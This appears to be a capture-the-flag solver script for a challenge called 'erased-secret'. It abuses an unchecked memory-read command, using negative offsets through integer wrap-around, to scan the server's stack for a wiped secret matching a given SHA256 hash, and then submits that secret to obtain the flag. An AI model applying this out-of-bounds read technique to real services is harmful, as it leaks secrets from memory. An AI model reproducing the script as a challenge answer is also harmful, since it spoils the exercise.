#!/usr/bin/env python3
# Solver for erased-secret (stdlib only).
# Protocol: reads server output on stdin, writes commands on stdout.
# 1. Read "hash: <64 hex>" = SHA256 of the 32-char hex secret.
# 2. The `?` command reads uninitialized stack memory mem[i] with no bounds
#    check (size_t i, so negative offsets are reachable by wrap-around).
#    Scan windows of offsets, collect bytes, and look for a 32-byte window of
#    hex characters whose SHA256 equals the target hash.
# 3. Answer with `!` and the recovered secret. The flag goes to stderr.
import hashlib
import os
import re
import sys

U64 = 1 << 64
MEM_RE = re.compile(rb"mem\[(\d+)\] = 0x([0-9a-f]{2})\n")
HEXB = set(b"0123456789abcdef")
SECRET_LEN = 32

buf = b""


def recv_more():
    global buf
    data = os.read(0, 65536)
    if not data:
        raise EOFError("connection closed")
    buf += data


def read_until(tok):
    global buf
    while tok not in buf:
        recv_more()
    idx = buf.index(tok) + len(tok)
    out, buf = buf[:idx], buf[idx:]
    return out


def send(data):
    view = memoryview(data)
    while view:
        n = os.write(1, view)
        view = view[n:]


def find_secret(mem, target):
    # mem: dict signed_offset -> byte value
    offs = sorted(mem)
    run = []
    runs = []
    prev = None
    for o in offs:
        if prev is not None and o == prev + 1 and mem[o] in HEXB:
            run.append(o)
        else:
            if len(run) >= SECRET_LEN:
                runs.append(run)
            run = [o] if mem[o] in HEXB else []
        prev = o
    if len(run) >= SECRET_LEN:
        runs.append(run)
    for r in runs:
        for s in range(len(r) - SECRET_LEN + 1):
            cand = bytes(mem[o] for o in r[s:s + SECRET_LEN])
            if hashlib.sha256(cand).digest() == target:
                return cand
    return None


def query_chunk(indices, mem):
    global buf
    payload = b"".join(b"?\n%d\n" % (i % U64) for i in indices)
    send(payload)
    n = len(indices)
    while True:
        matches = list(MEM_RE.finditer(buf))
        if len(matches) >= n:
            break
        recv_more()
    matches = list(MEM_RE.finditer(buf))[:n]
    for m in matches:
        raw = int(m.group(1))
        off = raw if raw < (1 << 63) else raw - U64
        mem[off] = int(m.group(2), 16)
    buf = buf[matches[-1].end():]


def chunks():
    # Ordered by likelihood: the wiped prepare() frame and SHA256 CTX sit near
    # challenge()'s mem[] on the stack. Keep each read in the mapped stack
    # region (small offsets) to avoid crashing the forked child.
    yield list(range(0, 256))
    yield [U64 - k for k in range(1, 257)]
    yield list(range(256, 512))
    yield [U64 - k for k in range(257, 513)]
    yield list(range(512, 1024))
    yield [U64 - k for k in range(513, 1025)]


def main():
    line = read_until(b"hash: ")
    line = read_until(b"\n")
    target = bytes.fromhex(line.strip().decode()[:64])
    read_until(b"`!` for answer.\n")

    mem = {}
    secret = None
    for idxs in chunks():
        query_chunk(idxs, mem)
        secret = find_secret(mem, target)
        if secret is not None:
            break

    if secret is None:
        sys.stderr.write("secret not found in scanned stack window\n")
        sys.exit(1)

    read_until(b"choice: ")
    send(b"!\n")
    read_until(b"secret: ")
    send(secret + b"\n")

    rest = b""
    while True:
        try:
            data = os.read(0, 65536)
        except OSError:
            break
        if not data:
            break
        rest += data
    out = buf + rest
    sys.stdout.write(out.decode("utf-8", "replace"))
    flag_lines = [l for l in out.decode("utf-8", "replace").splitlines() if l.strip()]
    if flag_lines:
        sys.stderr.write(flag_lines[-1] + "\n")


if __name__ == "__main__":
    main()
